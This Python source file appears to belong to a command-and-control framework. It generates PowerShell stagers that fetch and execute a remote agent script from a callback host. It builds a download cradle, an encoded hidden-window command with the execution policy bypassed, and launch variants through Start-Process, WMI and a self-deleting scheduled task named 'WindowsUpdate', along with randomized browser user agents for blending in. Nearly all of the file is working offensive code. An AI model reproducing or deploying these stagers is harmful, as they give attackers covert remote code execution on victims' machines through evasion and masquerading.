#!/usr/bin/env python3
"""PowerShell stager — template-based agent.ps1 generation and one-liner variants."""

import base64
import random
from pathlib import Path

_STAGERS_DIR = Path(__file__).resolve().parent

_USER_AGENTS = [
    # Chrome (Windows)
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    # Edge (Windows)
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36 Edg/129.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36 Edg/128.0.0.0",
    # Firefox (Windows)
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:131.0) Gecko/20100101 Firefox/131.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:130.0) Gecko/20100101 Firefox/130.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0",
    # Opera (Windows)
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 OPR/116.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 OPR/115.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36 OPR/114.0.0.0",
    # Brave (Windows) — same as Chrome but with Brave tag
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Brave/131",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Brave/130",
    # Windows 11 variants
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.2903.86",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.117 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.6668.90 Safari/537.36",
    # Older but still common
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:115.0) Gecko/20100101 Firefox/115.0",
]


def _build_tls_prefix(thumbprint: str | None) -> str:
    """Build the TLS prefix snippet for stager one-liners.

    With a thumbprint: pinned certificate validation (SHA-256 check).
    Without (non-TLS): empty string.
    """
    if not thumbprint:
        return ""
    # Single-quoted PS string — double quotes pass through to C# literally.
    # Avoid f-strings here because {{ / }} escaping conflicts with C# braces.
    cs = (
        "using System;using System.Net;using System.Net.Security;"
        "using System.Security.Cryptography;using System.Security.Cryptography.X509Certificates;"
        "public class P{public static void E(){ServicePointManager.ServerCertificateValidationCallback="
        "delegate(object s,X509Certificate c,X509Chain ch,SslPolicyErrors e)"
        '{using(var h=SHA256.Create()){return BitConverter.ToString(h.ComputeHash(c.GetRawCertData()))'
        '.Replace("-","")=="' + thumbprint + '";}};}}'
    )
    return (
        f"Add-Type '{cs}';[P]::E(); "
        "[System.Net.ServicePointManager]::SecurityProtocol="
        "[System.Net.SecurityProtocolType]::Tls12; "
    )


def compute_stager_oneliners(listener_info: dict) -> dict:
    """Build stager one-liner variants from a listener info dict.

    Returns dict with keys: listener, url, tls_prefix, download_cradle,
    invoke_webrequest, encoded_command, start_process, wmi_create, schtasks.
    """
    proto = "https" if listener_info["tls"] else "http"
    host = listener_info["callback_host"]
    port = listener_info["callback_port"]
    url = f"{proto}://{host}:{port}/agent.ps1"

    tls_prefix = _build_tls_prefix(listener_info.get("tls_thumbprint"))

    download_cradle = (
        f"{tls_prefix}IEX (New-Object Net.WebClient).DownloadString('{url}')"
    )
    invoke_webrequest = (
        f"{tls_prefix}IEX (iwr -UseBasicParsing -Uri '{url}').Content"
    )
    enc = base64.b64encode(download_cradle.encode("utf-16-le")).decode()
    encoded_command = f"powershell -ep bypass -w hidden -enc {enc}"

    start_process = (
        f'Start-Process -WindowStyle Hidden powershell -ArgumentList '
        f'"-ep bypass -w hidden -enc {enc}"'
    )
    wmi_create = (
        f'Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList '
        f'"powershell -ep bypass -w hidden -enc {enc}"'
    )
    schtasks = (
        f'schtasks /create /tn "WindowsUpdate" /tr '
        f'"powershell -ep bypass -w hidden -enc {enc}" '
        f'/sc once /st 00:00 /f && schtasks /run /tn "WindowsUpdate" /f '
        f'&& schtasks /delete /tn "WindowsUpdate" /f'
    )

    return {
        "listener": listener_info,
        "url": url,
        "tls_prefix": tls_prefix,
        "download_cradle": download_cradle,
        "invoke_webrequest": invoke_webrequest,
        "encoded_command": encoded_command,
        "start_process": start_process,
        "wmi_create": wmi_create,
        "schtasks": schtasks,
    }


def get_ps_stager(agent_ip, agent_port, use_tls, tls_thumbprint=None):
    """Read the agent.ps1 template and fill in placeholders."""
    proto = "https" if use_tls else "http"
    server_url = f"{proto}://{agent_ip}:{agent_port}"

    if use_tls:
        if not tls_thumbprint:
            raise ValueError("TLS enabled but no certificate thumbprint provided")
        tls_init = f"""\
    # Pinned certificate validation — reject if SHA-256 thumbprint mismatch
    try {{
        Add-Type @"
using System;
using System.Net;
using System.Net.Security;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
public class PinCheck {{
    public static void Enable() {{
        ServicePointManager.ServerCertificateValidationCallback =
            delegate(object sender, X509Certificate cert, X509Chain chain, SslPolicyErrors errors) {{
                using (var sha256 = SHA256.Create()) {{
                    byte[] hash = sha256.ComputeHash(cert.GetRawCertData());
                    string tp = BitConverter.ToString(hash).Replace("-", "");
                    return tp == "{tls_thumbprint}";
                }}
            }};
    }}
}}
"@
        [PinCheck]::Enable()
    }} catch {{}}
    [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12"""
    else:
        tls_init = ""

    template = (_STAGERS_DIR / "agent.ps1").read_text()
    script = template.replace("__PARADIGM_TLS_INIT__", tls_init)
    script = script.replace("__PARADIGM_SERVER__", server_url)
    script = script.replace("__PARADIGM_USER_AGENT__", random.choice(_USER_AGENTS))
    return script
